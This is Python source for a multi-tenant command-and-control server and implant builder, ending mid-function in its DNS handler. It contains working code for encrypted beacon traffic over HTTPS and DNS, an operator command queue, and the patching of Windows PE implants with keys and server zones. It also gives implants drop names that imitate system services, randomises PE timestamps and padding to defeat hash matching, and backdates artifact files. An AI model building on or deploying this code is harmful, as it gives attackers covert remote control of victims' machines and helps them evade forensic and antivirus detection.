#!/usr/bin/env python3
# bcn_server.py - multi-tenant beacon C2 server, operator console, implant builder
#
#   pip install cryptography
#   python bcn_server.py --zone c2.example.com
#
# SECTIONS
#   1 crypto        frame codec, slot recovery
#   2 store         sqlite: companies, operators, grants, audit, agents, artifacts
#   3 certs         per-company CA + leaf
#   4 builder       patch engine, cargo engine
#   5 core          routing, listeners, queues, dns
#   6 gui           login, tabs, console, managers, build dialog
#   7 headless      no-display fallback
#
# First run asks for an admin account. Trust each company's CA on that
# company's targets before deploying:  certutil -addstore -f Root certs/<id>/ca.crt

import argparse
import hashlib
import hmac
import ipaddress
import json
import os
import queue
import re
import secrets
import shutil
import socket
import sqlite3
import ssl
import struct
import subprocess
import sys
import threading
import time
from dataclasses import dataclass, field
from datetime import datetime, timedelta, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives.ciphers.aead import XChaCha20Poly1305
from cryptography.hazmat.primitives.kdf.hkdf import HKDF
from cryptography.x509.oid import NameOID

# ─────────────────────────────────────────────────────────── constants ──
VER = 1
MAX_BODY = 512 * 1024          # was 256K; report frames need headroom
DL_CHUNK = 96 * 1024           # matches implant CHUNK, 192K on the wire
SLOT = 128
KEY_SLOT_LEN = 8 + 32 + 1
KEY_MAGIC = b"BNKEY001"
BLOB_MAGIC = b"BNBLB001"
CFG_MAGIC = b"BNCFG001"
CFG_LEN = 192                  # was 128; widened for a real UA string
CFG_FIELDS = {"port": (10, 2), "marker": (12, 16), "ua": (64, 96), "sleep": (60, 4)}
DROP_OFF, DROP_W = 28, 8
CFG_BUILD = 160
DEFAULT_DROPS = ["svchost_helper", "netcfg", "diagtrack", "sysidle"]
DEFAULT_PSK = b"REPLACE-WITH-32-RANDOM-BYTES-PSK!!"
DEFAULT_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
DNS_SLICE = 1000
AGENT_RE = re.compile(r"^[0-9a-z]{4,32}$")
DB_PATH = "bcn.db"
CERT_ROOT = Path("certs")
TMPL_DIR = Path("templates")
ART_DIR = Path("artifacts")
ROLES = ("viewer", "operator", "admin")
PALETTE = ("#6fa8dc", "#7ec27e", "#e0b070", "#c98bd0", "#d08b8b", "#8bd0c9")
ARCHES = {0x8664: "x86_64", 0x014C: "x86", 0xAA64: "aarch64"}

# ═══════════════════════════════════════════════════════ 1. crypto ══

def rc4(key: bytes, data: bytes) -> bytes:
    s = list(range(256))
    j = 0
    for i in range(256):
        j = (j + s[i] + key[i % len(key)]) & 0xFF
        s[i], s[j] = s[j], s[i]
    out = bytearray()
    i = j = 0
    for b in data:
        i = (i + 1) & 0xFF
        j = (j + s[i]) & 0xFF
        s[i], s[j] = s[j], s[i]
        out.append(b ^ s[(s[i] + s[j]) & 0xFF])
    return bytes(out)


def xor_stream(key: bytes, data: bytes) -> bytes:
    out = bytearray()
    i = j = 0
    for b in data:
        j = (j + key[i % len(key)] + 1) & 0xFF
        i += 1
        out.append(b ^ key[j % len(key)])
    return bytes(out)


def rot_add(key: bytes, data: bytes) -> bytes:
    return bytes((((b << 3) | (b >> 5)) & 0xFF) ^ key[(n * 7 + 3) % len(key)]
                 for n, b in enumerate(data))


def rot_sub(key: bytes, data: bytes) -> bytes:
    return bytes((((b >> 3) | (b << 5)) & 0xFF) ^ key[(n * 7 + 3) % len(key)]
                 for n, b in enumerate(data))


def unapply(variant: int, key: bytes, data: bytes) -> bytes:
    if variant % 3 == 0:
        return xor_stream(key, data)
    if variant % 3 == 1:
        return rc4(key, data)
    return rot_sub(key, data)


def session_key(psk: bytes, agent: bytes) -> bytes:
    return HKDF(algorithm=hashes.SHA256(), length=32, salt=agent,
                info=b"bcn/v1").derive(psk)


def seal(psk: bytes, agent: str, seq: int, kind: str, data: bytes) -> bytes:
    nonce = os.urandom(24)
    pt = struct.pack(">I", seq) + kind.encode() + b"\x00" + data
    ct = XChaCha20Poly1305(session_key(psk, agent.encode())).encrypt(
        nonce, pt, agent.encode())
    return bytes([VER]) + nonce + ct


def unseal(psk: bytes, agent: str, frame: bytes) -> tuple[int, str, bytes]:
    if len(frame) < 26 or frame[0] != VER:
        raise ValueError("short frame")
    pt = XChaCha20Poly1305(session_key(psk, agent.encode())).decrypt(
        frame[1:25], frame[25:], agent.encode())
    if len(pt) < 5:
        raise ValueError("short plaintext")
    rest = pt[4:]
    z = rest.index(0)
    return struct.unpack(">I", pt[:4])[0], rest[:z].decode("latin1"), rest[z + 1:]


def _find_slot(img: bytes, magic: bytes, need: int, check) -> int | None:
    start = 0
    while True:
        at = img.find(magic, start)
        if at < 0:
            return None
        if at + need <= len(img) and check(img[at:]):
            return at
        start = at + 1


def recover_material(img: bytes) -> tuple[bytes, str]:
    kpos = _find_slot(img, KEY_MAGIC, KEY_SLOT_LEN, lambda s: s[40] <= 2)
    bpos = _find_slot(img, BLOB_MAGIC, SLOT,
                      lambda s: 0 < int.from_bytes(s[9:11], "little") <= SLOT - 11)
    if kpos is None or bpos is None:
        raise ValueError("no live slots (binary never regenerated?)")
    key = img[kpos + 8:kpos + 40]
    n = int.from_bytes(img[bpos + 9:bpos + 11], "little")
    pt = unapply(img[bpos + 8], key, img[bpos + 11:bpos + 11 + n])
    plen = pt[0]
    if 1 + plen > len(pt):
        raise ValueError("truncated blob")
    return pt[1:1 + plen], pt[1 + plen:].decode("latin1")


# ════════════════════════════════════════════════════════ 2. store ══

SCHEMA = """
CREATE TABLE IF NOT EXISTS tenants(
  id TEXT PRIMARY KEY, name TEXT NOT NULL, zone TEXT NOT NULL UNIQUE,
  psk BLOB NOT NULL, enabled INTEGER NOT NULL DEFAULT 1,
  transport TEXT NOT NULL DEFAULT 'tls',
  max_body INTEGER NOT NULL DEFAULT 524288, queue_cap INTEGER NOT NULL DEFAULT 64,
  crt TEXT, key TEXT, created REAL NOT NULL);
CREATE TABLE IF NOT EXISTS operators(
  id TEXT PRIMARY KEY, name TEXT NOT NULL UNIQUE, pw TEXT NOT NULL,
  role TEXT NOT NULL DEFAULT 'operator', created REAL NOT NULL);
CREATE TABLE IF NOT EXISTS grants(
  op TEXT NOT NULL, tenant TEXT NOT NULL, PRIMARY KEY(op, tenant));
CREATE TABLE IF NOT EXISTS audit(
  ts REAL NOT NULL, op TEXT, tenant TEXT, action TEXT NOT NULL, detail TEXT);
CREATE TABLE IF NOT EXISTS agents(
  tenant TEXT NOT NULL, aid TEXT NOT NULL, ip TEXT, host TEXT, user TEXT,
  os TEXT, admin INTEGER DEFAULT 0, transport TEXT, first REAL, last REAL,
  seq INTEGER NOT NULL DEFAULT 1, PRIMARY KEY(tenant, aid));
CREATE TABLE IF NOT EXISTS artifacts(
  id TEXT PRIMARY KEY, tenant TEXT NOT NULL, profile TEXT NOT NULL,
  engine TEXT NOT NULL, path TEXT NOT NULL, sha256 TEXT NOT NULL,
  size INTEGER NOT NULL, arch TEXT, created REAL NOT NULL);
"""


def hash_pw(pw: str) -> str:
    salt = os.urandom(16)
    dk = hashlib.scrypt(pw.encode(), salt=salt, n=2 ** 14, r=8, p=1, dklen=32)
    return f"scrypt${salt.hex()}${dk.hex()}"


def verify_pw(pw: str, stored: str) -> bool:
    try:
        _, salt, want = stored.split("$")
    except ValueError:
        return False
    dk = hashlib.scrypt(pw.encode(), salt=bytes.fromhex(salt),
                        n=2 ** 14, r=8, p=1, dklen=32)
    return hmac.compare_digest(dk.hex(), want)


class Store:
    def __init__(self, path: str = DB_PATH):
        self.db = sqlite3.connect(path, check_same_thread=False)
        self.db.row_factory = sqlite3.Row
        self.db.executescript(SCHEMA)
        self.lock = threading.RLock()
        self.sessions: dict[str, tuple[str, float]] = {}

    def tenants(self, all_: bool = False) -> list[sqlite3.Row]:
        q = "SELECT * FROM tenants" + ("" if all_ else " WHERE enabled=1")
        return self.db.execute(q + " ORDER BY name").fetchall()

    def tenant(self, tid: str):
        return self.db.execute("SELECT * FROM tenants WHERE id=?", (tid,)).fetchone()

    def add_tenant(self, name, zone, psk, max_body, queue_cap, transport, actor) -> str:
        tid = secrets.token_hex(6)
        with self.lock:
            self.db.execute(
                "INSERT INTO tenants(id,name,zone,psk,max_body,queue_cap,"
                "transport,created) VALUES(?,?,?,?,?,?,?,?)",
                (tid, name, zone.lower().strip("."), psk, max_body, queue_cap,
                 transport, time.time()))
            self.db.commit()
        self.audit(actor, tid, "tenant.create", zone)
        return tid

    def update_tenant(self, tid: str, **f) -> None:
        if not f:
            return
        cols = ", ".join(f"{k}=?" for k in f)
        with self.lock:
            self.db.execute(f"UPDATE tenants SET {cols} WHERE id=?",
                            (*f.values(), tid))
            self.db.commit()

    def rotate_psk(self, tid: str, actor) -> bytes:
        psk = secrets.token_bytes(32)
        self.update_tenant(tid, psk=psk)
        self.audit(actor, tid, "tenant.psk_rotate", psk.hex()[:16])
        return psk

    def delete_tenant(self, tid: str, actor) -> None:
        with self.lock:
            self.db.execute("DELETE FROM tenants WHERE id=?", (tid,))
            for t in ("agents", "artifacts"):
                self.db.execute(f"DELETE FROM {t} WHERE tenant=?", (tid,))
            self.db.execute("DELETE FROM grants WHERE tenant=?", (tid,))
            self.db.commit()
        self.audit(actor, tid, "tenant.delete", "")

    def resolve(self, host: str | None, sni: str | None):
        for name in (host, sni):
            if not name:
                continue
            name = name.split(":")[0].lower().strip(".")
            row = self.db.execute(
                "SELECT * FROM tenants WHERE enabled=1 AND zone=?", (name,)
            ).fetchone()
            if row:
                return row
            best = None
            for row in self.tenants():
                z = row["zone"]
                if name.endswith("." + z) and (best is None or len(z) > len(best["zone"])):
                    best = row
            if best:
                return best
        return None

    def resolve_by_psk(self, aid: str, frame: bytes):
        for row in self.tenants():
            try:
                unseal(bytes(row["psk"]), aid, frame)
                return row
            except Exception:  # noqa: BLE001
                continue
        return None

    def ops_empty(self) -> bool:
        return self.db.execute("SELECT 1 FROM operators LIMIT 1").fetchone() is None

    def operators(self) -> list[sqlite3.Row]:
        return self.db.execute("SELECT * FROM operators ORDER BY name").fetchall()

    def add_op(self, name, pw, role, grants, actor="bootstrap") -> str:
        if role not in ROLES:
            raise ValueError(f"role must be one of {ROLES}")
        oid = secrets.token_hex(6)
        with self.lock:
            self.db.execute("INSERT INTO operators(id,name,pw,role,created)"
                            " VALUES(?,?,?,?,?)",
                            (oid, name, hash_pw(pw), role, time.time()))
            self.db.executemany("INSERT INTO grants(op,tenant) VALUES(?,?)",
                                [(oid, g) for g in grants])
            self.db.commit()
        self.audit(actor, None, "op.create", f"{name}:{role}")
        return oid

    def delete_op(self, oid: str, actor) -> None:
        with self.lock:
            self.db.execute("DELETE FROM operators WHERE id=?", (oid,))
            self.db.execute("DELETE FROM grants WHERE op=?", (oid,))
            self.db.commit()
        self.audit(actor, None, "op.delete", oid)

    def login(self, name: str, pw: str):
        row = self.db.execute("SELECT * FROM operators WHERE name=?", (name,)).fetchone()
        if not row or not verify_pw(pw, row["pw"]):
            return None
        tok = secrets.token_urlsafe(24)
        self.sessions[tok] = (row["id"], time.time() + 8 * 3600)
        self.audit(row["id"], None, "auth.login", name)
        return tok

    def session(self, tok: str):
        ent = self.sessions.get(tok)
        if not ent or ent[1] < time.time():
            self.sessions.pop(tok, None)
            return None
        return self.db.execute("SELECT * FROM operators WHERE id=?",
                               (ent[0],)).fetchone()

    def allowed(self, op, tid: str) -> bool:
        if op is None:
            return False
        if op["role"] == "admin":
            return True
        return self.db.execute("SELECT 1 FROM grants WHERE op=? AND tenant=?",
                               (op["id"], tid)).fetchone() is not None

    def can_write(self, op) -> bool:
        return op is not None and op["role"] in ("operator", "admin")

    def audit(self, op, tenant, action, detail) -> None:
        with self.lock:
            self.db.execute("INSERT INTO audit(ts,op,tenant,action,detail)"
                            " VALUES(?,?,?,?,?)",
                            (time.time(), op, tenant, action, detail or ""))
            self.db.commit()

    def audit_tail(self, n: int = 300) -> list[sqlite3.Row]:
        return self.db.execute(
            "SELECT a.*, o.name FROM audit a LEFT JOIN operators o ON o.id=a.op"
            " ORDER BY a.ts DESC LIMIT ?", (n,)).fetchall()

    def artifacts(self, tid: str) -> list[sqlite3.Row]:
        return self.db.execute(
            "SELECT * FROM artifacts WHERE tenant=? ORDER BY created DESC",
            (tid,)).fetchall()


# ════════════════════════════════════════════════════════ 3. certs ══

def _name(cn: str) -> x509.Name:
    return x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, cn)])


def _local_ips() -> list[str]:
    ips = ["127.0.0.1"]
    try:
        ips += socket.gethostbyname_ex(socket.gethostname())[2]
    except OSError:
        pass
    return ips


def issue(zone: str, outdir: Path) -> tuple[str, str]:
    outdir.mkdir(parents=True, exist_ok=True)
    crt, key = outdir / "leaf.crt", outdir / "leaf.key"
    ca_crt, ca_key = outdir / "ca.crt", outdir / "ca.key"
    if crt.exists() and key.exists():
        return str(crt), str(key)

    now = datetime.now(timezone.utc)
    cak = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    ca = (x509.CertificateBuilder().subject_name(_name(f"{zone} CA"))
          .issuer_name(_name(f"{zone} CA")).public_key(cak.public_key())
          .serial_number(x509.random_serial_number())
          .not_valid_before(now - timedelta(days=1))
          .not_valid_after(now + timedelta(days=3650))
          .add_extension(x509.BasicConstraints(ca=True, path_length=None), critical=True)
          .sign(cak, hashes.SHA256()))
    lk = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    san = [x509.DNSName(zone)]
    san += [x509.IPAddress(ipaddress.IPv4Address(i)) for i in _local_ips()]
    leaf = (x509.CertificateBuilder().subject_name(_name(zone))
            .issuer_name(ca.subject).public_key(lk.public_key())
            .serial_number(x509.random_serial_number())
            .not_valid_before(now - timedelta(days=1))
            .not_valid_after(now + timedelta(days=825))
            .add_extension(x509.SubjectAlternativeName(san), critical=False)
            .sign(cak, hashes.SHA256()))

    ca_crt.write_bytes(ca.public_bytes(serialization.Encoding.PEM))
    crt.write_bytes(leaf.public_bytes(serialization.Encoding.PEM))
    for p, obj in ((ca_key, cak), (key, lk)):
        p.write_bytes(obj.private_bytes(
            serialization.Encoding.PEM,
            serialization.PrivateFormat.TraditionalOpenSSL,
            serialization.NoEncryption()))
        os.chmod(p, 0o600)
    return str(crt), str(key)


# ══════════════════════════════════════════════════════ 4. builder ══

class BuildError(Exception):
    pass


def _slot(img: bytes, magic: bytes, need: int, ok) -> int:
    at = 0
    while True:
        at = img.find(magic, at)
        if at < 0:
            raise BuildError(f"slot {magic!r} missing (template too old or regenerated)")
        if at + need <= len(img) and ok(img[at:]):
            return at
        at += 1


def machine_of(img: bytes) -> int:
    if img[:2] != b"MZ":
        raise BuildError("template is not a PE")
    pe = struct.unpack_from("<I", img, 0x3C)[0]
    if struct.unpack_from("<I", img, pe)[0] != 0x4550:
        raise BuildError("bad PE signature")
    return struct.unpack_from("<H", img, pe + 4)[0]


def profiles() -> list[dict]:
    out = []
    if not TMPL_DIR.is_dir():
        return out
    for d in sorted(TMPL_DIR.iterdir()):
        meta = d / "meta.json"
        if meta.is_file():
            try:
                info = json.loads(meta.read_text())
            except ValueError:
                continue
            info["dir"] = str(d)
            out.append(info)
    return out


def _patch_cfg(img: bytearray, cfg: dict) -> None:
    at = _slot(bytes(img), CFG_MAGIC, CFG_LEN, lambda s: True)
    img[at + 8] = 1
    for key, (off, width) in CFG_FIELDS.items():
        if key == "port":
            port = int(cfg["port"])
            if not 1 <= port <= 65535:
                raise BuildError("port out of range")
            struct.pack_into("<H", img, at + off, port)
        elif key == "sleep":
            struct.pack_into("<I", img, at + off, int(cfg["sleep"]))
        else:
            raw = str(cfg.get(key, "")).encode()
            if len(raw) > width:
                raise BuildError(f"{key} exceeds {width} bytes")
            img[at + off:at + off + width] = raw.ljust(width, b"\x00")
    drops = [d for d in (cfg.get("drop_names") or DEFAULT_DROPS) if d][:4]
    for i in range(4):
        raw = (drops[i] if i < len(drops) else f"svc{i}").encode()
        if len(raw) > DROP_W:
            raise BuildError(f"drop name {raw!r} exceeds {DROP_W} bytes")
        img[at + DROP_OFF + i * DROP_W:at + DROP_OFF + (i + 1) * DROP_W] = \
            raw.ljust(DROP_W, b"\x00")
    img[at + CFG_BUILD:at + CFG_BUILD + 12] = secrets.token_hex(6).encode()


def _patch_material(img: bytearray, psk: bytes, zone: str) -> None:
    kpos = _slot(bytes(img), KEY_MAGIC, KEY_SLOT_LEN, lambda s: s[40] <= 2)
    bpos = _slot(bytes(img), BLOB_MAGIC, SLOT,
                 lambda s: int.from_bytes(s[9:11], "little") <= SLOT - 11)
    key = os.urandom(32)
    variant = secrets.randbelow(3)
    pt = bytes([len(psk)]) + psk + zone.encode()
    if len(pt) + 11 > SLOT:
        raise BuildError("zone too long for blob slot")
    ct = (xor_stream, rc4, rot_add)[variant](key, pt)
    img[kpos + 8:kpos + 40] = key
    img[kpos + 40] = variant
    img[bpos + 8] = variant
    img[bpos + 9:bpos + 11] = struct.pack("<H", len(ct))
    img[bpos + 11:bpos + 11 + len(ct)] = ct
    img[bpos + 11 + len(ct):bpos + SLOT] = bytes(SLOT - 11 - len(ct))


def _patch_header(img: bytearray) -> None:
    pe = struct.unpack_from("<I", img, 0x3C)[0]
    struct.pack_into("<I", img, pe + 8, 1_600_000_000 + secrets.randbelow(100_000_000))
    struct.pack_into("<I", img, pe + 88, 0)


def _check_template(img: bytes, profile: dict) -> None:
    arch = ARCHES.get(machine_of(img))
    if arch is None:
        raise BuildError("unknown template architecture")
    if profile.get("arch") and arch != profile["arch"]:
        raise BuildError(f"template is {arch}, profile wants {profile['arch']}")


def build_patched(tenant, profile: dict, cfg: dict, psk: bytes) -> bytes:
    img = bytearray((Path(profile["dir"]) / profile["file"]).read_bytes())
    _check_template(bytes(img), profile)
    _patch_material(img, psk, tenant["zone"])
    _patch_cfg(img, cfg)
    _patch_header(img)
    img.extend(os.urandom(secrets.randbelow(2048)))
    return bytes(img)


def build_cargo(tenant, profile: dict, cfg: dict, psk: bytes) -> bytes:
    if not shutil.which("cargo"):
        raise BuildError("cargo not on PATH")
    src = Path(profile["dir"])
    if not (src / "Cargo.toml").is_file():
        raise BuildError("template is not a cargo project")
    (src / "src" / "cfg.rs").unlink(missing_ok=True)   # CFG now comes from the slot
    target = f"{profile['arch']}-pc-windows-msvc"
    proc = subprocess.run(["cargo", "build", "--release", "--target", target],
                          cwd=src, capture_output=True, text=True)
    if proc.returncode != 0:
        raise BuildError((proc.stderr or "cargo failed")[-1500:])
    out = src / "target" / target / "release" / profile["file"]
    img = bytearray(out.read_bytes())
    _patch_material(img, psk, tenant["zone"])
    _patch_cfg(img, cfg)
    _patch_header(img)
    return bytes(img)


def init_template(spec: str) -> int:
    parts = spec.split(":")
    if len(parts) < 2:
        print("usage: --init-template name:file[:arch]")
        return 1
    name, file = parts[0], parts[1]
    src = Path(file)
    if not src.is_file():
        print(f"missing {src}")
        return 1
    img = src.read_bytes()
    try:
        arch = parts[2] if len(parts) > 2 else ARCHES[machine_of(img)]
    except (BuildError, KeyError) as exc:
        print(f"rejecting {src}: {exc or 'unknown machine type'}")
        return 1
    try:
        _slot(img, CFG_MAGIC, CFG_LEN, lambda s: True)
        _slot(img, KEY_MAGIC, KEY_SLOT_LEN, lambda s: s[40] <= 2)
        _slot(img, BLOB_MAGIC, SLOT,
              lambda s: int.from_bytes(s[9:11], "little") <= SLOT - 11)
    except BuildError as exc:
        print(f"rejecting {src}: {exc} (rebuild from patched source)")
        return 1
    d = TMPL_DIR / name
    d.mkdir(parents=True, exist_ok=True)
    shutil.copy2(src, d / src.name)
    stage = "dll" if src.suffix.lower() == ".dll" else "exe"
    (d / "meta.json").write_text(
        json.dumps({"name": name, "file": src.name, "arch": arch, "stage": stage},
                   indent=2) + "\n")
    print(f"registered {d} ({arch}, {stage})")
    return 0


# ═════════════════════════════════════════════════════════ 5. core ══

@dataclass
class Agent:
    key: str
    tenant: str
    id: str
    ip: str = ""
    host: str = ""
    user: str = ""
    os: str = ""
    admin: bool = False
    transport: str = ""
    first: float = field(default_factory=time.time)
    last: float = field(default_factory=time.time)
    seq: int = 1
    queue: list = field(default_factory=list)
    last_cmd: str = ""
    busy: str = ""
    dns_buf: bytearray = field(default_factory=bytearray)
    dns_buf_at: float = 0.0          # [FIX 7] stale-partial guard
    dns_pending: str = ""
    dns_cursor: int = 0


class Core:
    def __init__(self, store: Store, ui: queue.Queue, cfg: dict):
        self.store = store
        self.ui = ui
        self.cfg = cfg
        self.lock = threading.RLock()
        self.agents: dict[str, Agent] = {}
        self.running = False
        self.httpd = None
        self.dns_sock = None
        self._ctxs: dict[str, ssl.SSLContext] = {}
        self._base_ctx = None

    def emit(self, *ev):
        self.ui.put(ev)

    def ctx_for(self, row) -> ssl.SSLContext:
        tid = row["id"]
        with self.lock:
            if tid in self._ctxs:
                return self._ctxs[tid]
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(row["crt"], row["key"])
        with self.lock:
            self._ctxs[tid] = ctx
        return ctx

    def drop_ctx(self, tid: str) -> None:
        with self.lock:
            self._ctxs.pop(tid, None)

    def agent(self, tid: str, aid: str, ip: str, transport: str) -> Agent | None:
        if not AGENT_RE.match(aid):
            return None
        key = f"{tid}/{aid}"
        with self.lock:
            a = self.agents.get(key)
            if a is None:
                row = self.store.db.execute(
                    "SELECT seq FROM agents WHERE tenant=? AND aid=?",
                    (tid, aid)).fetchone()
                a = Agent(key=key, tenant=tid, id=aid, seq=(row["seq"] if row else 1))
                self.agents[key] = a
                self.emit("new", key)
                a.queue.append("sysinfo")
            a.ip = ip or a.ip
            a.transport = transport
            a.last = time.time()
            return a

    def _bump(self, a: Agent) -> int:
        with self.lock:
            seq = a.seq
            a.seq += 1
            self.store.db.execute(
                "INSERT INTO agents(tenant,aid,seq) VALUES(?,?,?)"
                " ON CONFLICT(tenant,aid) DO UPDATE SET seq=excluded.seq",
                (a.tenant, a.id, a.seq))
            self.store.db.commit()
            return seq

    def send(self, tid: str, aid: str, line: str, actor: str | None = None) -> bool:
        a = self.agents.get(f"{tid}/{aid}")
        if a is None or (a.busy and a.busy != "q"):
            return False
        with self.lock:
            if len(a.queue) >= self.store.tenant(tid)["queue_cap"]:
                self.emit("out", a.key, False, "queue full\n", "err")
                return False
            a.queue.append(line)
        self.store.audit(actor, tid, "cmd", line)
        self.emit("out", a.key, True, f"> {line}\n", "cmd")
        return True

    def _next_cmd(self, a: Agent, turbo: bool) -> bytes:
        with self.lock:
            if a.queue:
                a.last_cmd = a.queue.pop(0)
            elif turbo and time.time() - a.last < 180:
                a.last_cmd = " "
            else:
                a.last_cmd = ""
            return a.last_cmd.encode()

    def process(self, tid: str, aid: str, kind: str, body: bytes,
                ip: str, transport: str, turbo: bool = False):
        a = self.agent(tid, aid, ip, transport)
        if a is None:
            return None
        if kind == "reg":
            return "res", self.store.tenant(tid)["transport"].encode()
        if kind == "res":
            self.report(a, body)
            return "res", b""
        if kind == "cmd":
            return "cmd", self._next_cmd(a, turbo)
        return "res", b""

    def report(self, a: Agent, body: bytes) -> None:
        ok = body[:1] == b"1"
        text = body[2:].decode("utf-8", "replace") if len(body) > 1 else ""
        a.last = time.time()
        for line in text.splitlines()[:12]:
            k, _, v = line.partition(" ")
            v = v.strip()
            if k == "user":
                a.user = v
            elif k == "host":
                a.host = v
            elif k == "admin":
                a.admin = v == "true"
            elif k == "os":
                a.os = v
        is_chunk = re.match(r"^\d+/\d+", text) is not None
        if is_chunk and (a.busy == "down" or a.last_cmd.startswith("download ")):
            self.emit("chunk", a.key, text)
            return
        if not text.strip() and a.last_cmd == " ":
            self.emit("upd", a.key)
            return
        self.emit("out", a.key, ok, text or "(no output)\n", "out")
        self.emit("upd", a.key)

    def build(self, tid: str, profile_name: str, cfg: dict, actor: str) -> Path:
        tenant = self.store.tenant(tid)
        if tenant is None:
            raise BuildError("no such company")
        profile = next((p for p in profiles() if p["name"] == profile_name), None)
        if profile is None:
            raise BuildError(f"no template {profile_name!r}")
        psk = secrets.token_bytes(32) if cfg.get("rotate") else bytes(tenant["psk"])
        if cfg.get("engine") == "cargo":
            img = build_cargo(tenant, profile, cfg, psk)
        else:
            img = build_patched(tenant, profile, cfg, psk)
        outdir = ART_DIR / tid
        outdir.mkdir(parents=True, exist_ok=True)
        ext = ".dll" if profile.get("stage") == "dll" else ".exe"
        path = outdir / f"{profile['name']}_{int(time.time())}_{secrets.token_hex(3)}{ext}"
        path.write_bytes(img)
        stamp = time.time() - secrets.randbelow(90 * 86400)
        os.utime(path, (stamp, stamp))
        digest = hashlib.sha256(img).hexdigest()
        self.store.db.execute(
            "INSERT INTO artifacts(id,tenant,profile,engine,path,sha256,size,arch,"
            "created) VALUES(?,?,?,?,?,?,?,?,?)",
            (secrets.token_hex(8), tid, profile["name"], cfg.get("engine", "patch"),
             str(path), digest, len(img), profile.get("arch"), time.time()))
        self.store.db.commit()
        self.store.audit(actor, tid, "build", f"{profile['name']}/{digest[:12]}")
        if cfg.get("rotate"):
            self.store.update_tenant(tid, psk=psk)
            self.store.audit(actor, tid, "tenant.psk_rotate", psk.hex()[:16])
        return path

    def start(self, host: str, https_port: int, dns_port: int) -> None:
        if self.running:
            return
        self._base_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        crt, key = issue(self.cfg["zone"], CERT_ROOT / "_default")
        self._base_ctx.load_cert_chain(crt, key)

        def sni_cb(sslobj, name, _ctx):
            sslobj.sni = name
            row = self.store.resolve(None, name)
            if row and row["crt"] and row["key"]:
                try:
                    sslobj.context = self.ctx_for(row)
                except (ssl.SSLError, OSError):
                    pass

        self._base_ctx.set_servername_callback(sni_cb)
        core = self

        class Handler(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def log_message(self, *_a):
                pass

            def _reply(self, frame: bytes) -> None:
                self.close_connection = True
                self.send_response(200)
                self.send_header("Content-Type", "application/octet-stream")
                self.send_header("Content-Length", str(len(frame)))
                self.send_header("Connection", "close")
                self.end_headers()
                if frame:
                    self.wfile.write(frame)

            def do_POST(self):
                tenant = core.store.resolve(
                    self.headers.get("Host"), getattr(self.connection, "sni", None))
                try:
                    n = int(self.headers.get("Content-Length") or 0)
                except ValueError:
                    n = 0
                body = self.rfile.read(n) if 0 < n <= MAX_BODY * 4 else b""
                aid = (self.headers.get("X-Request-Id") or "").strip()
                kind = self.path.rstrip("/").rsplit("/", 1)[-1]
                if tenant is None and body:
                    tenant = core.store.resolve_by_psk(aid, body)
                if tenant is None:
                    return self._reply(b"")
                if len(body) > tenant["max_body"]:
                    core.emit("log", f"[{tenant['name']}] oversized {len(body)}")
                    return self._reply(b"")
                frame = None
                try:
                    _, rkind, rdata = unseal(bytes(tenant["psk"]), aid, body)
                    out = core.process(tenant["id"], aid, rkind, rdata,
                                       self.client_address[0], "tls",
                                       bool(core.cfg.get("turbo")))
                    if out:
                        a = core.agents[f"{tenant['id']}/{aid}"]
                        frame = seal(bytes(tenant["psk"]), aid, core._bump(a),
                                     out[0], out[1])
                except Exception as exc:  # noqa: BLE001
                    core.emit("log", f"[{tenant['name']}] reject {aid or '?'}: {exc}")
                self._reply(frame or b"")

        httpd = ThreadingHTTPServer((host, https_port), Handler)
        httpd.daemon_threads = True
        httpd.socket = self._base_ctx.wrap_socket(httpd.socket, server_side=True)
        self.httpd = httpd
        threading.Thread(target=httpd.serve_forever, daemon=True).start()
        self.emit("log", f"https on {host}:{https_port}")

        self.dns_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.dns_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.dns_sock.bind((host, dns_port))
        threading.Thread(target=self._dns_loop, daemon=True).start()
        self.emit("log", f"dns on {host}:{dns_port}")
        self.running = True
        self.emit("status", "listening")

    def stop(self) -> None:
        self.running = False
        if self.httpd:
            threading.Thread(target=self.httpd.shutdown, daemon=True).start()
            self.httpd = None
        if self.dns_sock:
            try:
                self.dns_sock.close()
            except OSError:
                pass
            self.dns_sock = None
        self.emit("status", "stopped")

    def _dns_loop(self) -> None:
        sock = self.dns_sock
        while self.running and sock:
            try:
                pkt, addr = sock.recvfrom(4096)
            except OSError:
                break
            try:
                resp = self._dns_handle(pkt, addr[0])
            except Exception as exc:  # noqa: BLE001
                self.emit("log", f"dns error: {exc}")
                resp = None
            if resp:
                try:
                    sock.sendto(resp, addr)
                except OSError:
                    pass

    def _dns_handle(self, pkt: bytes, ip: str) -> bytes | None:
        if len(pkt) < 17:
            return None
        qid = pkt[:2]
        pos, labels = 12, []
        while pos < len(pkt):
            ln = pkt[pos]
            if ln == 0:
                pos += 1
                break
            if ln & 0xC0:
                pos += 1
                break
            labels.append(pkt[pos + 1:pos + 1 + ln].decode("latin1").lower())
            pos += 1 + ln
        if pos + 4 > len(pkt):
            return None
        qtype = struct.unpack(">H", pkt[pos:pos + 2])[0]
        question = pkt[12:pos + 4]

        tenant = aid = None
        for row in self.store.db.execute(
                "SELECT * FROM tenants WHERE enabled=1 ORDER BY length(zone) DESC"):
            zl = row["zone"].split(".")
            if labels[-len(zl):] == zl and len(labels) > len(zl):
                tenant, aid = row, labels[-len(zl) - 1]
                break
        if tenant is None:
            return None
        a = self.agents.get(f"{tenant['id']}/{aid}") or \
            self.agent(tenant["id"], aid, ip, "dns")
        if a is None:
            return None
        a.transport, a.last = "dns", time.time()

        wire = "".join(labels[:-len(tenant["zone"].split(".")) - 1])
        if qtype == 16 and wire:
            # [FIX 7] a non-hex label is a poll: leave the buffer alone
            try:
                chunk = bytes.fromhex(wire)
            except ValueError:
                chunk = None
            if chunk is not None:
